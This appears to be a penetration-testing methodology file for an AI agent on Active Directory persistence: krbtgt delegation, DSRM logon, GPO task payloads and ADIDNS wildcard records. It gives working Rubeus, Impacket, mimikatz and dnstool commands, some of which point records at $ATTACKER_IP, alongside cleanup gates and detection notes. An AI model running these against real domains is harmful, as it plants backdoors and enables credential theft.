# AD Persistence — krbtgt Delegation, DSRM, GPO & ADIDNS

## krbtgt Delegation Abuse

**Theory**: configure RBCD directly on `krbtgt` — write its
`msDS-AllowedToActOnBehalfOfOtherIdentity` to name a controlled account (needs one SPN, real or
contrived). A TGT is mechanically a service ticket *for the krbtgt service*, so
S4U2self+S4U2proxy against `krbtgt/DOMAIN` mints a TGT-equivalent for the impersonated user.
Needs DA-equivalent to configure once, but never the `krbtgt` key (no DCSync) — different
prerequisite and audit trail than golden tickets. `Protected Users` / "sensitive" still block
the S4U2self step.

```bash
# UNIX-like — Impacket
rbcd.py -delegate-from 'ControlledAccountWithSPN' -delegate-to 'krbtgt' -dc-ip $DC_IP -action write 'DOMAIN'/'PrivilegedAccount':'StrongPassword'
getST.py -spn "krbtgt/$DOMAIN" -impersonate "TargetedAccount" -dc-ip $DC_IP 'DOMAIN'/'ControlledAccountWithSPN':'PasswordOfControlledAccountWithSPN'
KRB5CCNAME='TargetedAccount@krbtgt_DOMAIN@DOMAIN.ccache' getST.py -spn 'cifs/target' -k -no-pass 'DOMAIN'/'TargetedAccount'
```

```powershell
# Windows — Set-ADUser + Rubeus
Set-ADUser krbtgt -PrincipalsAllowedToDelegateToAccount ControlledAccountWithSPN
Rubeus.exe s4u /nowrap /impersonateuser:"TargetedAccount" /msdsspn:"krbtgt/$DOMAIN" /domain:"DOMAIN" /user:"ControlledAccountWithSPN" /rc4:$NThash
Rubeus.exe asktgs /service:"cifs/target" /ticket:"base64ticket...." /ptt
```

**Reporting/detection notes**: remediation needs a double krbtgt reset **and** clearing
`msDS-AllowedToActOnBehalfOfOtherIdentity` — the reset alone does not remove this backdoor.
Detection: that attribute should never be populated on `krbtgt`; flag
any `TGS-REQ`(4769) naming `krbtgt` as the target service.

## DSRM Password Persistence

**Theory**: every DC has a local `Administrator` account for Directory Services Restore Mode,
set at DCPromo and almost never rotated. It's a SAM-local account, so its hash is DC-specific
and extractable with DA/local-admin via `lsadump::sam`. Default: usable only in DSRM;
`HKLM\System\CurrentControlSet\Control\Lsa\DsrmAdminLogonBehavior` governs it:

- `0` (default): usable only when booted into DSRM.
- `1`: usable whenever the local AD DS service is stopped.
- `2`: usable at all times, including over the network — this is the
  persistence-enabling value.

**Practice**:

```powershell
# On the DC, with DA/local-admin rights
mimikatz.exe "token::elevate" "lsadump::sam"       # dump the local DSRM Administrator hash

# Allow DSRM credential use over the network at all times
New-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Lsa" -Name "DsrmAdminLogonBehavior" -Value 2 -PropertyType DWORD
# (or Set-ItemProperty if the value already exists)

# Pass-the-hash as the DSRM Administrator
mimikatz.exe "sekurlsa::pth /domain:<DC_NAME> /user:Administrator /ntlm:<NTLM_HASH> /run:powershell.exe"
```

**Reporting/detection notes**: a domain-independent fallback — it survives domain-level
remediation (krbtgt reset, user password resets), so flag in the writeup that DSRM password
rotation on every DC is a separate remediation step. Detection: monitor `DsrmAdminLogonBehavior`
for a non-default value (1 or 2) via registry auditing or Sysmon Event ID 13; Event ID 4794
fires on a DSRM *password reset*, not on this key changing.

## GPO-Based Persistence (scheduled task / startup script)

**Theory**: a GPO linked to an OU re-applies at every refresh (~90–120 min) and at
boot/logon, so an **immediate scheduled task** or **startup script** in a GPO you control is
standing SYSTEM code execution on every linked machine — survives reboots and password resets.
Write/link mechanics: `skill_ref('ad-methodology', 'gpo-abuse')`; only on an **owned or
operator-approved** GPO, under the sign-off list in `skill_load('ad-methodology')` § Actions Requiring Explicit Client Sign-Off.

**Practice** — every step is a `state-change`: `record_fixture` the GPO/task
before creating, `record_cleanup` after removal, proof only on the owned test
OU's test machine:

```powershell
# 1. owned GPO linked to the owned OU (preferred: everything under a registered name)
$name = 'Assessment-<id>'                      # record_fixture first (state-change gate)
New-GPO -Name $name | New-GPLink -Target 'OU=AssessmentTest,DC=lab,DC=local' -LinkEnabled Yes   # gPLink on the owned OU

# 2. add the payload to that GPO — immediate scheduled task as SYSTEM, or a startup script
$gpo = Get-GPO -Name $name
#   edit Machine\Preferences\ScheduledTasks\ScheduledTasks.xml (task runs the payload, trigger: logon/refresh)
#   or drop Machine\Scripts\Startup\<script>.ps1 + Scripts.ini in
#   \\$env:USERDOMAIN\SYSVOL\$env:USERDOMAIN\Policies\{$($gpo.Id)}\Machine\   (SYSTEM at boot)

# 3. force refresh on the one test machine and verify the effect there
gpupdate /force                                # on the owned test machine only
# verify: schtasks /query /tn <taskname>  /  the startup script's marker file or logon event

# 4. cleanup — unlink, delete, verify gone
Remove-GPLink -Name $name -Target 'OU=AssessmentTest,DC=lab,DC=local'
Remove-GPO -Name $name                          # deletes the SYSVOL Policies\{GUID} dir too
Get-GPO -Name $name                             # must return nothing; Get-GPLink -All on the OU shows no link
```

On an **existing approved** GPO instead of one you created: copy the SYSVOL
file you are about to change first, add only the one task/script, and on
cleanup restore the original file and diff to prove it — never leave a modified
production GPO behind.

**Detection**: alert on GPO creation/linking outside change windows (directory
object events 5137/5141 on `CN=Policies,CN=System` and on the OU's `gPLink`),
on new `ScheduledTasks.xml` / `Scripts.ini` under SYSVOL `Policies\{...}`, on
client-side scheduled-task creation (event 4698) and on scripts executing
from SYSVOL as SYSTEM; retrospectively, diff GPO exports and BloodHound
`GPLink`/`Owns` edges against a known-good snapshot.

## ADIDNS Persistence (wildcard / record injection)

**Theory**: AD-integrated DNS zones (`CN=MicrosoftDNS,DC=DomainDnsZones,…` and
ForestDnsZones) ship with a default ACE granting **Authenticated Users `CreateChild` on
`dnsNode` objects** — any domain user can add a record, including a **wildcard** (`*`), which
answers every unregistered name in the zone (e.g. `wpad.<domain>`), feeding NTLM capture or
relay to an attacker listener (`references/relay-poisoning.md` § WebClient / WebDAV coercion booster;
`references/relay-ntlm.md` § NTLM relay; receivers per `references/relay-lateral-movement.md` § Listener Ports). DNS-level persistence — survives reboots and
account changes, invisible to host-based DNS monitoring.

**Verify the right first** (read-only):

```powershell
# Windows + Powermad (not in the image — /opt/resources/windows or operator-provisioned)
Import-Module .\Powermad.psd1
Get-ADIDNSZone                                   # zones across DomainDnsZones/ForestDnsZones/System
Get-ADIDNSPermission -Zone <zone>                # zone DACL: Authenticated Users CreateChild on dnsNode
```

```bash
# pod — dnstool.py (krbrelayx venv), read-only zone/record listing:
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" --print-zones "$DC_IP"
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r '*' -a query "$DC_IP"
```

**Practice** — `state-change` gate: `record_fixture` the record first, proof
only on an operator-approved test zone/object, removal verified before close:

```bash
# wildcard record: answers every unregistered name in the current-domain zone
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r '*' -a add -d "$ATTACKER_IP" -t A --ttl 300 "$DC_IP"
# targeted record in another zone
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" --zone <zone> -r 'wpad' -a add -d "$ATTACKER_IP" "$DC_IP"
```

```powershell
# Windows + Powermad
New-ADIDNSNode -Node '*'  -Data "$ATTACKER_IP" -Type A -Zone <zone> -DomainController <dc> -Domain <domain> -Verbose
New-ADIDNSNode -Node 'wpad' -Data "$ATTACKER_IP" -Zone <zone> -Verbose
```

**What it enables / proof**: with the wildcard in place,
`nslookup <anything-unregistered>.<domain>` returns the attacker IP, and a
client resolving `wpad.<domain>` (or a coerced hostname) connects to the
attacker listener, whose log shows the victim's NTLM authentication — capture
it (offline cracking only through the operator crack gate,
`gate_request(kind="crack", …)`) or relay it per
`references/relay-ntlm.md` § NTLM relay. Proof on the approved
test object: one lookup against the test name plus one captured auth from a
test client.

**Cleanup — verify the removal**:

```bash
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r '*' -a remove "$DC_IP"      # tombstone
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r '*' -a ldapdelete "$DC_IP"  # delete from LDAP
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/dnstool.py -u "$DOMAIN\\$USER" -p "$PASSWORD" -r '*' -a query "$DC_IP"       # must return nothing
nslookup <anything-unregistered>.<domain> "$DC_IP"                      # must be NXDOMAIN
```

```powershell
Remove-ADIDNSNode -Node '*' -Zone <zone> -Verbose
Get-ADIDNSNodeAttribute -Node '*' -Attribute dnsRecord     # must be empty
```

Then `record_cleanup(id="fx-N", status="resolved")` — resolved only once the
query above shows the record gone. If the zone/node DACL was also modified
(e.g. `Grant-ADIDNSPermission -Node '*' -Principal "authenticated users"`
widening the ACE), revert it with `Revoke-ADIDNSPermission` and verify with
`Get-ADIDNSPermission`.

**Detection**: new `dnsNode` objects under the `CN=MicrosoftDNS` partitions
(LDAP object-add auditing / directory event 5137), a `*` node present in any
zone (`Get-ADIDNSNodeAttribute -Node '*'` / dnstool `-a query`), zone DACL
changes, DNS audit logs on the DCs; the downstream signal is clients resolving
unexpected names to a single host.

## Next steps

- Privilege/object access needed to reach these (DA, KDS root key, DC-local admin, Config NC write) → `references/recon-objects.md`
- Certificate-based persistence (golden cert, rogue CA, ADCS DACL backdoors) → `skill_ref('adcs-methodology', 'adcs-relay-forgery')`
- Kerberos mechanics feeding these: S4U for krbtgt delegation → `references/kerberos-delegation.md`; PKINIT/UnPAC for Shadow Credentials → `references/kerberos-relay-pac.md` § UnPAC-the-Hash
- Broader credential theft → `references/credential-access.md`; Shadow Credentials tooling → `skill_ref('adcs-methodology', 'adcs-shadow-credentials')`
- Coercion/relay chained into DCShadow/Shadow Credentials → `references/relay-lateral-movement.md`, `references/relay-ntlm.md`
- Cross-forest SID History → `references/trusts-sid.md`; PAM/bastion → `references/trusts-pam-federation.md`; inter-realm forged tickets → `references/trusts.md`
- SCCM persistence → `skill_ref('sccm-methodology', 'sccm-client-persistence')`
- GPO write/link mechanics behind the GPO persistence above → `skill_ref('ad-methodology', 'gpo-abuse')`
- ADIDNS records feeding WebClient coercion and capture → `references/relay-poisoning.md`; NTLM relay → `references/relay-ntlm.md`
